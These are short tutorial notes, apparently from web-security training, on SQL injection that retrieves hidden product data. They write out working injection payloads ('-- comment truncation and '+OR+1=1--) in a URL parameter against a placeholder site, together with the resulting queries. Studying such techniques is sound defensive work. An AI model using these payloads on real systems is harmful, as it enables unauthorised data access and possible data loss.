# Retrieving hidden data

Having website

https://insecure-website.com/products?category=Gifts

We have a normal following key

*SELECT * FROM products WHERE category = 'Gifts' AND released = 1*

We want to access to restricted data i.e with no specification for "released" 

https://insecure-website.com/products?category=Gifts'--

*--* is a comment indicator and ignores all the other instructions sent in the query

*SELECT * FROM products WHERE category = 'Gifts'--' AND released = 1*

Another way is to use +OR+1=1-- which is just *TRUE*

https://insecure-website.com/products?category=Gifts'+OR+1=1--

You can insert '+OR+1=1-- right after **=** in the web address

The following query is

*SELECT * FROM products WHERE category = 'Gifts' OR 1=1--' AND released = 1*

**Beware of using 1=1 with DELETE or UPDATE queries due to accident data loss**

